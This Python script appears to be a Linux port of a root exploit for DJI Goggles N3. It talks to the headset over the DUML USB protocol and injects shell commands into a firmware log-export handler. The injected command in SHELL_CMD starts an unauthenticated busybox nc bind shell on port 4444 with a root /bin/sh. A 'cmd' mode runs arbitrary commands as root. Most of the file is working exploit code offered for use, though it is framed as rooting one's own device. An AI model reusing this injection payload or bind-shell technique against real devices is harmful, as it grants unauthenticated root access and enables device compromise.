#!/usr/bin/env python3
"""n3duml.py - Linux root trigger for the DJI Goggles N3 (pyusb / libusb-1.0).

This is the Linux port of the Windows-only `exploit/spawn_shell.py` +
`exploit/libusb0_dji.py` transport. It reproduces the exact DUML framing,
CRC, handshake and root-shell trigger byte-for-byte; the ONLY thing that
changes is the USB transport: the libusb-win32 ctypes DLL binding is
replaced by pyusb on libusb-1.0.

Why the Windows version needs a special DLL (and Linux does not):
  On Windows DJI's BULK_DRIVER binds the vendor interfaces MI_03..MI_07 to a
  libusb-win32 *fork*, so libusb-1.0 cannot claim them - hence the ctypes
  binding to that fork. On Linux there is no such conflict: we simply detach
  the kernel driver and claim the interface through libusb-1.0.

Safety (unchanged from the Windows tool):
  * Root is SESSION-ONLY. It reverts on every power cycle - re-root each flight.
  * Never write to /system (dm-verity; bricking risk).
  * This script only spawns/kills a busybox `nc` listener; it writes nothing.

Usage:
  python3 n3duml.py spawn            # spawn root shell (busybox nc on :4444);
                                     # auto-retries with a full DUML session
                                     # init if the minimal handshake yields
                                     # no listener (docs/RELEASE-v1.2.1.md)
  python3 n3duml.py stop             # kill the root shell listener
  python3 n3duml.py cmd "id"         # run a one-shot command, print replies
  python3 n3duml.py cmd "id" --full  # same, after a full DUML session init
  python3 n3duml.py status           # probe whether the root shell is up

After `spawn`, connect with:  nc 192.168.60.2 4444
"""
import os
import sys
import time
import struct
import socket

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import crc_tables  # local copy of the DJI DUML CRC tables (T8 / T16)

try:
    import usb.core
    import usb.util
except ImportError:
    sys.exit("pyusb is not installed.  Install it with:  pip install pyusb")

# --- protocol constants (identical to the Windows exploit) -----------------
VID = 0x2CA3          # DJI vendor id
SENDER = 0x2A         # our DUML sender id used for the session/handshake
DST = 0x5D            # root-shell handler destination
CS = 0x19             # command set
CID = 0x31            # command id
PREFIX = 'foo'        # satisfies the handler's dedup strncmp
# Try every nc the firmware may ship, in order: busybox in either common
# location, then toybox. Pick the first that exists and loop on it forever
# so the listener survives the spawn probe's own TCP connection (a bare
# `nc -l` serves ONE connection and exits -- the probe would eat it and
# leave nothing for the user). Mirrors the confirmed payload in
# docs/REPRODUCE.md and app/tools/spawn_shell.py.
#
# Two hardening bits vs. the bare REPRODUCE.md form:
#   * `[ -x $b ] &&` before the loop: if NONE of the three binaries exists,
#     do not start the loop at all (otherwise `$b nc` fails instantly and the
#     `while :` spins the CPU forever).
#   * `2>/dev/null` on the loop: keep a failing nc's stderr off the device
#     console/log, same as the confirmed payload.
# The handler splices this into `busybox df | grep <str>` and runs it via
# system(), so it must stay a single line of valid POSIX sh -- verified with
# `sh -n` and kept under the 255-byte DUML payload cap.
SHELL_CMD = ('foo;(b=/system/xbin/busybox; [ -x $b ] || b=/system/bin/busybox; '
             '[ -x $b ] || b=/system/bin/toybox; '
             '[ -x $b ] && while :; do $b nc -l -p 4444 -e /system/bin/sh; '
             'sleep 1; done 2>/dev/null &)')
STOP_CMD = "foo;pkill -f 'nc -l'"
ROOT_IP = '192.168.60.2'
ROOT_PORT = 4444

T8 = crc_tables.T8
T16 = crc_tables.T16


# --- DUML CRC + framing (byte-for-byte port of exploit/n3_file.py) ---------
def crc8(b):
    c = 0x77
    for x in b:
        c = T8[(c ^ x) & 0xFF]
    return c


def crc16(b):
    c = 0x3692
    for x in b:
        c = T16[(c ^ x) & 0xFF] ^ (c >> 8)
    return c & 0xFFFF


def frame(body):
    n = len(body) + 6
    hdr = bytes([0x55, n & 0xFF, ((n >> 8) & 3) | 4])
    f = hdr + bytes([crc8(hdr)]) + body
    c = crc16(f)
    return f + bytes([c & 0xFF, c >> 8])


def pkt(sender, dst, seq, cs, cid, payload, ack=0x40):
    return frame(bytes([sender, dst, seq & 0xFF, seq >> 8, ack, cs, cid]) + payload)


def body_of(fr):
    if len(fr) < 11 or fr[0] != 0x55:
        return None
    return fr[4:-2]


def build(cmd):
    """Wrap a shell command in the root-handler payload: 01 02 00 <len> <cmd> 00."""
    b = cmd.encode()
    if len(b) > 0xFF:
        raise SystemExit('command too long (%d > 255)' % len(b))
    return bytes([0x01, 0x02, 0x00, len(b)]) + b + b'\x00'


# --- pyusb transport + DUML session ----------------------------------------
class DumlLinux:
    """pyusb-backed equivalent of the Windows Duml class."""

    def __init__(self):
        self.dev = None
        self.ep_out = None
        self.ep_in = None
        self.iface = None
        self.buf = b''

    # -- connection ---------------------------------------------------------
    def open(self):
        dev = usb.core.find(idVendor=VID)
        if dev is None:
            raise SystemExit(
                'DJI N3 not found (VID 0x%04x). Connect it with a DATA cable, '
                'power it on, and check `lsusb`.' % VID)
        self.dev = dev

        # Ensure a configuration is active.
        try:
            cfg = dev.get_active_configuration()
        except usb.core.USBError:
            cfg = None
        if cfg is None:
            try:
                cfg = dev.set_configuration()
            except usb.core.USBError as e:
                raise SystemExit('cannot set USB configuration: %s' % e)

        # Find the DUML interface: the one carrying BOTH endpoint 0x04 (out)
        # and 0x85 (in). This mirrors parse_config() in the Windows code.
        target = None
        for intf in cfg:
            addrs = [ep.bEndpointAddress for ep in intf]
            if 0x04 in addrs and 0x85 in addrs:
                target = intf
                break
        if target is None:
            raise SystemExit('no DUML interface (endpoints 0x04 + 0x85) found')
        self.iface = target.bInterfaceNumber

        # Detach any kernel driver bound to this interface.
        try:
            if dev.is_kernel_driver_active(self.iface):
                dev.detach_kernel_driver(self.iface)
        except (usb.core.USBError, NotImplementedError, AttributeError):
            pass

        # Claim the interface (retry after setting configuration, like Windows).
        # NOTE: pyusb exposes claiming as usb.util.claim_interface(dev, intf),
        # not as a Device method (that is the libusb-win32 C API shape).
        try:
            usb.util.claim_interface(dev, self.iface)
        except usb.core.USBError:
            try:
                dev.set_configuration()
                usb.util.claim_interface(dev, self.iface)
            except usb.core.USBError as e:
                raise SystemExit(
                    'cannot claim interface %d: %s\n'
                    'If this is a permissions error, run with sudo or add a '
                    'udev rule (see README).' % (self.iface, e))

        # Resolve the two bulk endpoints.
        self.ep_out = usb.util.find_descriptor(
            target,
            custom_match=lambda e: e.bEndpointAddress == 0x04)
        self.ep_in = usb.util.find_descriptor(
            target,
            custom_match=lambda e: e.bEndpointAddress == 0x85)
        if self.ep_out is None or self.ep_in is None:
            raise SystemExit('could not resolve DUML endpoints 0x04 / 0x85')

        print('[*] N3 iface %d out=0x%02x in=0x%02x' % (self.iface, 0x04, 0x85))
        hr = self.handshake()
        print('[*] handshake replies: %d' % len(hr))

    # -- low-level I/O ------------------------------------------------------
    def _write(self, data, timeout=500):
        try:
            self.ep_out.write(data, timeout)
        except usb.core.USBError as e:
            raise SystemExit('USB write failed: %s' % e)

    def handshake(self):
        """Identical to the Windows handshake: 4 raw INIT bodies + 24 x 0xBC."""
        INIT = [
            bytes([0x2A, 0x1F, 0x10, 0x27, 0x40, 0x00, 0x01]),
            bytes([0x2A, 0x5C, 0x11, 0x27, 0x40, 0x00, 0x51, 0x04]),
            bytes([0x2A, 0x9C, 0x12, 0x27, 0x42, 0x00, 0x32, 0x00]),
            bytes([0x2A, 0x9C, 0x13, 0x27, 0x42, 0x00, 0x32, 0x31, 0x31, 0x00, 0x00, 0x00]),
        ]
        for b in INIT:
            self._write(b)
        for i in range(24):
            b = bytes([0x2A, 0xBC, (0x14 + i) & 0xFF, 0x27, 0x40, 0x00,
                       0x4F, 0x01, 0x00, i, 0x00, 0x00, 0xE8, 0x03, 0x00, 0x00])
            self._write(b)
        return self.drain(500)

    def full_init(self):
        """DJI Assistant-style session init -- verbatim port of
        app/tools/n3_file.py Duml.full_init().

        The Windows app retries the RCE after this fuller session init when
        the minimal handshake produced no listener (docs/RELEASE-v1.2.1.md).
        Firmware v01.00.1000 may need it: there the minimal handshake alone
        yields ack=c0 with no listener on 4444.
        """
        S = 0x2900
        self.send(0x1f, 0, 0x01, b'', S + 0)
        self.send(0x59, 0, 0x01, b'', S + 1)
        self.drain(400)
        self.send(0x5c, 0, 0x51, bytes([0x04, 0x05]), S + 2)
        self.drain(300)
        self.send(0x9c, 0x32, 0x00, bytes([0x0c]), S + 3, ack=0x42)
        self.send(0x9c, 0x32, 0x31, bytes([0x31, 0, 0, 0, 0]), S + 4, ack=0x42)
        self.drain(400)
        for idx in range(14):
            self.send(0xbc, 0, 0x4f,
                      bytes([0x01]) + struct.pack('<H', idx) + b'\x00\x00' + struct.pack('<I', 1000),
                      S + 10 + idx)
        self.drain(500)
        self.send(0x3c, 0, 0x4a, bytes([0xea, 0x07, 0x0b, 0x0b, 0x16, 0x3b, 0x23]), S + 30)
        self.drain(300)
        self.send(0x59, 0, 0xff, b'', S + 31)
        self.drain(300)
        for cid, pl in ((0xe0, b'\x00\x00'), (0xe5, b'\x00\x00'), (0xe9, b'\xff\xff')):
            self.send(0x59, 3, cid, pl, S + 32)
        self.drain(400)
        self.send(0x59, 3, 0xe0, b'\x01\x00', S + 35)
        self.drain(300)
        for idx in range(15):
            self.send(0x59, 3, 0xe1, bytes([0, 0]) + struct.pack('<H', idx), S + 40 + idx)
            self.drain(80)
        self.send(0x59, 3, 0xe2, bytes([0, 0, 1, 0, 0, 0]), S + 60)
        self.send(0x59, 3, 0xe2, bytes([0, 0, 1, 0, 3, 0]), S + 61)
        self.drain(500)

    def drain(self, ms, on_frame=None):
        """Read + parse replies for `ms` milliseconds. Port of Duml.drain()."""
        got = []
        end = time.time() + ms / 1000.0
        MAGIC = b'\x21\x12\xad\xde'
        while time.time() < end:
            try:
                r = self.ep_in.read(4096, 60)
            except usb.core.USBTimeoutError:
                r = None
            except usb.core.USBError:
                r = None
            if r is None:
                continue
            self.buf += bytes(r)
            while True:
                mi = self.buf.find(MAGIC)
                fi = self.buf.find(b'\x55')
                if mi >= 0 and (fi < 0 or mi < fi):
                    if len(self.buf) < mi + 24:
                        break
                    inner_len = struct.unpack_from('<I', self.buf, mi + 20)[0]
                    if inner_len < 12 or inner_len > 1100:
                        self.buf = self.buf[mi + 4:]
                        continue
                    if len(self.buf) < mi + 24 + inner_len:
                        break
                    fr = self.buf[mi + 24:mi + 24 + inner_len]
                    self.buf = self.buf[mi + 24 + inner_len:]
                    got.append(fr)
                    if on_frame:
                        on_frame(fr)
                    continue
                if fi < 0:
                    if not self.buf:
                        break
                    self.buf = b''
                    break
                if fi:
                    self.buf = self.buf[fi:]
                if len(self.buf) < 12:
                    break
                vl = self.buf[1] | (self.buf[2] << 8)
                whole = vl & 0x3FF
                if whole < 12 or len(self.buf) < whole:
                    if not (vl & 0x300) or whole > 1100:
                        self.buf = self.buf[1:]
                        continue
                    break
                fr = self.buf[:whole]
                self.buf = self.buf[whole:]
                got.append(fr)
                if on_frame:
                    on_frame(fr)
        return got

    def send(self, dst, cs, cid, payload, seq, ack=0x40):
        f = pkt(SENDER, dst, seq, cs, cid, payload, ack)
        self._write(f, 500)
        return f

    def close(self):
        try:
            usb.util.dispose_resources(self.dev)
        except Exception:
            pass


# --- high-level root actions ------------------------------------------------
# Ack codes the log-export handler can return (docs/ROOT-EXPLOIT.md §4). The
# trigger prints these so a failure names the layer that broke instead of
# forcing the user to guess.
ACK_MEANINGS = {
    0x00: 'system() returned 0 -- injected command ran',
    0xe8: 'df|grep found no SD card, but the shell DID run',
    0xe0: 'no handler at this (cs,cid) -- firmware may differ',
    0xd7: 'log exporter is busy -- wait a few seconds, then retry',
}


def ack_meaning(ack):
    return ACK_MEANINGS.get(ack, 'unrecognised ack -- see docs/ROOT-EXPLOIT.md')


def verify_shell(timeout=3):
    """Deep-check the root shell: connect AND confirm `id` actually answers.

    A bare TCP connect only proves the port is open. The failure mode we hit
    before was "nc connected but `id` returned nothing" -- the listener was
    bound but not exec'ing a shell. This probe sends `id` and reads the reply,
    so spawn can tell a real shell from a dead port instead of reporting a
    false "listener is UP".

    Returns (state, detail):
      'shell'   - connected AND `id` returned output -> real root shell
      'bound'   - connected but `id` returned nothing -> nc bound, not exec'ing
      'refused' - nothing bound on the port (network/route is fine)
      'timeout' - no route to the goggles (RNDIS link/IP down)
      'error'   - any other OSError
    """
    try:
        s = socket.create_connection((ROOT_IP, ROOT_PORT), timeout=timeout)
    except ConnectionRefusedError:
        return 'refused', ''
    except socket.timeout:
        return 'timeout', ''
    except OSError as e:
        return 'error', str(e)
    try:
        s.settimeout(timeout)
        s.sendall(b'id\n')
        data = s.recv(4096)
        s.close()
        if data:
            return 'shell', data.decode(errors='replace')
        return 'bound', ''
    except OSError:
        # recv timeout or reset: connected, but no shell answered.
        try:
            s.close()
        except OSError:
            pass
        return 'bound', ''


def report_shell(state, detail):
    """Print the verify_shell() outcome. Caller decides whether to retry."""
    if state == 'shell':
        print('[+] root shell is UP and answering at %s:%d' % (ROOT_IP, ROOT_PORT))
        first = detail.strip().splitlines()[0] if detail.strip() else ''
        if first:
            print('[+] id says: %s' % first)
        print('[*] now run:  nc %s %d' % (ROOT_IP, ROOT_PORT))
    elif state == 'bound':
        print('[+] something is bound on %d but `id` returned nothing.' % ROOT_PORT)
        print("    The listener is up but NOT exec'ing a shell -- the nc binary")
        print('    likely lacks -e support. Retrying will not fix that; see the')
        print('    README section "If the shell does not bind".')


def send_cmd(cmd, wait_ms=2000, full_init=False):
    """Open a DUML session, fire the root-handler packet, collect replies.

    With full_init=True the DJI Assistant-style session init (the same
    sequence the Windows app uses for file reads) runs before the RCE
    packet -- the documented retry for when the minimal handshake yields
    no listener (docs/RELEASE-v1.2.1.md).
    """
    d = DumlLinux()
    d.open()
    try:
        d.drain(200)
        if full_init:
            d.full_init()
        f = pkt(0x0A, DST, 0x9000, CS, CID, build(cmd), 0x40)
        try:
            d.ep_out.write(f, 800)
        except usb.core.USBError as e:
            raise SystemExit('exploit write failed: %s' % e)
        replies = []

        def on(fr):
            b = body_of(fr)
            if not b or len(b) < 7:
                return
            if b[5] == CS and b[6] == CID:
                replies.append((b[4], b[7:]))

        d.drain(wait_ms, on)
        return replies
    finally:
        d.close()


def main():
    if len(sys.argv) < 2 or sys.argv[1] in ('-h', '--help'):
        print(__doc__)
        sys.exit(0 if len(sys.argv) > 1 else 1)
    action = sys.argv[1]

    if action == 'spawn':
        # Kill any half-started listener first so we never end up with two
        # competing `nc -l` loops on the same port (mirrors the Windows app).
        send_cmd(STOP_CMD, wait_ms=1000)
        time.sleep(0.6)

        print('[*] spawning root shell (attempt 1: minimal handshake) ...')
        replies = send_cmd(SHELL_CMD)
        if not replies:
            print('[-] no DUML reply to the trigger (USB link may be down; the')
            print('    shell probe below is the real test)')
        for ack, pl in replies:
            print('spawn -> ack=%02x  [%s]' % (ack, ack_meaning(ack)))

        # Deep probe: a real shell answers `id`, not just an open port.
        state, detail = verify_shell()
        report_shell(state, detail)
        if state in ('shell', 'bound'):
            # 'shell' = done. 'bound' = listener is up but not exec'ing a
            # shell; a full-init retry cannot fix that, so stop here.
            return

        # No listener bound: retry after the full DUML session init, exactly
        # like the Windows app does (docs/RELEASE-v1.2.1.md). Zero risk: this
        # is extra PC-side DUML traffic, nothing is written to the device.
        print('[*] no listener bound yet (%s)' % state)
        print('[*] attempt 2: retrying after full DUML session init ...')
        send_cmd(STOP_CMD, wait_ms=1000)
        time.sleep(0.6)
        replies = send_cmd(SHELL_CMD, full_init=True)
        for ack, pl in replies:
            print('spawn(full) -> ack=%02x  [%s]' % (ack, ack_meaning(ack)))

        state, detail = verify_shell()
        report_shell(state, detail)
        if state == 'shell':
            return
        if state == 'bound':
            return
        print('[-] still no listener (%s)' % state)
        print('    The trigger was accepted (ack) but no shell bound. This is')
        print('    NOT a firmware-version verdict -- n3duml.py never reads the')
        print('    version. Usual causes, in order:')
        print('      1. the nc binary lacks -e support (binds, never execs)')
        print('      2. no busybox/toybox nc at the tried paths')
        print('    Confirm what is actually bound with:')
        print('      nc -vz -w3 %s %d' % (ROOT_IP, ROOT_PORT))
        print('    Do NOT loop the exploit. See README "If the shell does not bind".')

    elif action == 'stop':
        send_cmd(STOP_CMD, wait_ms=1000)
        time.sleep(0.6)
        print('[+] root shell stop command sent.')

    elif action == 'cmd':
        if len(sys.argv) < 3:
            sys.exit('usage: n3duml.py cmd "<command>" [--full]')
        c = sys.argv[2]
        full = '--full' in sys.argv[3:]
        if not c.startswith(PREFIX):
            c = PREFIX + ';' + c
        if full:
            print('[*] full DUML session init before command ...')
        replies = send_cmd(c, full_init=full)
        if not replies:
            print('[-] no DUML reply (device may not be rooted, or USB link down)')
        for ack, pl in replies:
            print('ack=%02x  %s' % (ack, pl.decode(errors='replace')))

    elif action == 'status':
        # Same deep probe spawn uses, so the two commands can never disagree:
        # connect failure = network/route; connected-but-silent = bound but not
        # exec'ing a shell; `id` output = real shell.
        state, detail = verify_shell()
        if state == 'shell':
            print('[+] root shell is UP:')
            print(detail)
        elif state == 'bound':
            print('[+] connected to %s:%d but `id` returned nothing.'
                  % (ROOT_IP, ROOT_PORT))
            print("    Listener is bound but not exec'ing a shell -- the")
            print('    busybox/toybox nc may lack -e support. See README.')
        elif state == 'refused':
            print('[-] %s:%d refused -- nothing is bound there.' % (ROOT_IP, ROOT_PORT))
            print('    Network is fine; the shell did not start. Run `spawn`,')
            print('    then verify with:  nc -vz -w3 %s %d' % (ROOT_IP, ROOT_PORT))
            sys.exit(1)
        elif state == 'timeout':
            print('[-] connect to %s:%d timed out -- no route to the goggles.'
                  % (ROOT_IP, ROOT_PORT))
            print('    The RNDIS link is down or has no IP. Re-run the network')
            print('    step (ip link set up + ip addr add), then ping 192.168.60.2.')
            sys.exit(1)
        else:
            print('[-] connect to %s:%d failed: %s' % (ROOT_IP, ROOT_PORT, detail))
            sys.exit(1)

    else:
        print('unknown action: %s' % action)
        print(__doc__)
        sys.exit(1)


if __name__ == '__main__':
    main()